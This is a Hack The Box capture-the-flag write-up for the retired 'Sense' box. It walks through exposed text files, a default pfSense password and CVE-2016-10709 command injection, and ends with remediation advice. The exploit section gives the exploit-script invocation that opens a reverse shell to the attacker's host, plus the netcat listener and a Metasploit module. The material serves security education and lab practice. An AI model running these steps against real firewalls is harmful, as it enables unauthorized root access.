# Hack The Box — Sense

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** FreeBSD (pfSense 2.1.3)
**Target IP:** 10.10.10.60
**Skills:** Information disclosure via publicly reachable text files, default-password credential guessing informed by an in-character hint, pfSense 2.1.3 authenticated OS command injection (CVE-2016-10709, `status_rrd_graph_img.php`)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Sense is a compact box built around a pfSense firewall appliance's web management interface. Two plaintext files left reachable on the web server do all the heavy lifting: one confirms that a known vulnerability was only partially patched, and the other hands over a valid username with an in-character hint about the password. Logging in discloses the exact pfSense version, which maps directly to a well-known authenticated command-injection bug — and because pfSense's web interface runs as root by design, exploiting it skips straight to a root shell with no separate privilege-escalation phase at all.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 80 | HTTP (redirects to 443) |
| 443 | HTTPS — pfSense web login |

Port 80 simply forwards to the HTTPS pfSense login page; default pfSense credentials (`admin:pfsense`) are tried first and fail.

### Web enumeration
Directory brute-forcing against the pfSense install turns up two plaintext files that were evidently never meant to stay reachable in a production deployment:
- **`/changelog.txt`** — reads like an internal maintenance note, stating that **two of three known vulnerabilities have been patched**, with the third explicitly deferred to "the next maintenance window." This is effectively a direct admission that the box remains vulnerable to something specific.
- **`/system-users.txt`** — reads like an internal support ticket: *"Please create the following user — username: Rohit — password: company defaults."* The phrase "company defaults" isn't a literal password; it's a pointer to pfSense's own well-known default password, **`pfsense`**.

Logging in with `rohit` (lowercase — pfSense's login is case-sensitive) and `pfsense` succeeds, landing on the pfSense dashboard, which discloses the exact running version: **pfSense 2.1.3-RELEASE (amd64)**.

## Initial Access

**Technique: pfSense 2.1.3 authenticated OS command injection via `status_rrd_graph_img.php` (CVE-2016-10709)**

Cross-referencing the exact version against `searchsploit` confirms it as vulnerable to a documented authenticated command-injection flaw: the `status_rrd_graph_img.php` page, used internally by pfSense to render RRD (Round-Robin Database) traffic graphs, builds a shell command using parameters taken from the request **without properly sanitizing a pipe (`|`) character**, among others. Because this page is reachable by any authenticated user regardless of their actual administrative permission level, and because pfSense's web interface (`php-fpm`/`lighttpd` serving the GUI) runs with **root privileges by design** (since the firewall GUI needs to reconfigure low-level networking, routing, and `pf` firewall rules directly), successfully injecting a command through this page executes it immediately as **root** — collapsing what would normally be a separate "get a low-priv shell, then escalate" sequence into one step.

A published Python exploit script (EDB-43560) automates sending the crafted request with the injected reverse-shell payload:
```bash
python3 exploit.py --rhost 10.10.10.60 --lhost 10.10.14.XX --lport 4444 --username rohit --password pfsense
```
With a listener running:
```bash
nc -lnvp 4444
```
the script authenticates using the recovered `rohit:pfsense` credentials, submits the crafted request to `status_rrd_graph_img.php` with the injected command, and the resulting shell connects back — landing directly as **root**.

*(Equivalently, Metasploit ships a ready-made module for this exact vulnerability, used as an alternative path to the identical outcome: `exploit/unix/http/pfsense_graph_injection_exec`, configured with `RHOST`, `RPORT 443`, `USERNAME rohit`, and `PASSWORD pfsense`, returns a Meterpreter session; dropping to a plain shell with the `shell` command confirms the session is running as root.)*

User flag: `[REDACTED]`
Root flag: `[REDACTED]`

(Both flags are retrievable from the same session, since the initial exploitation already lands at root privilege — there is no separate privilege-escalation phase on this box.)

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Information disclosure via publicly reachable internal files | `changelog.txt` and `system-users.txt` — internal notes never meant for public access — were left reachable on the production web server | Remove or restrict access to any internal documentation, changelogs, or support artifacts from a public-facing web root |
| Default/predictable password for a newly created account | The `rohit` account was left with the vendor's documented default password rather than a unique one being set | Always change default credentials immediately upon account creation, regardless of the platform's own documented defaults |
| pfSense 2.1.3 authenticated command injection (CVE-2016-10709) | `status_rrd_graph_img.php` failed to sanitize a pipe character in its parameters before building a shell command | Upgrade pfSense to a patched version (≥ 2.3); apply all outstanding security patches rather than deferring them, as the box's own `changelog.txt` shows was done here |
| Web management interface running as root | pfSense's GUI process runs with full root privileges, meaning any code-execution bug in it is immediately a full system compromise | This is largely inherent to pfSense's architecture (the GUI needs to manage low-level networking); mitigate by restricting GUI access to trusted management networks only and keeping the platform fully patched |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- Searchsploit (CVE-2016-10709 / EDB-43560 reference)
- Python (exploit script)
- Netcat
- Metasploit Framework (`exploit/unix/http/pfsense_graph_injection_exec`) — alternative path
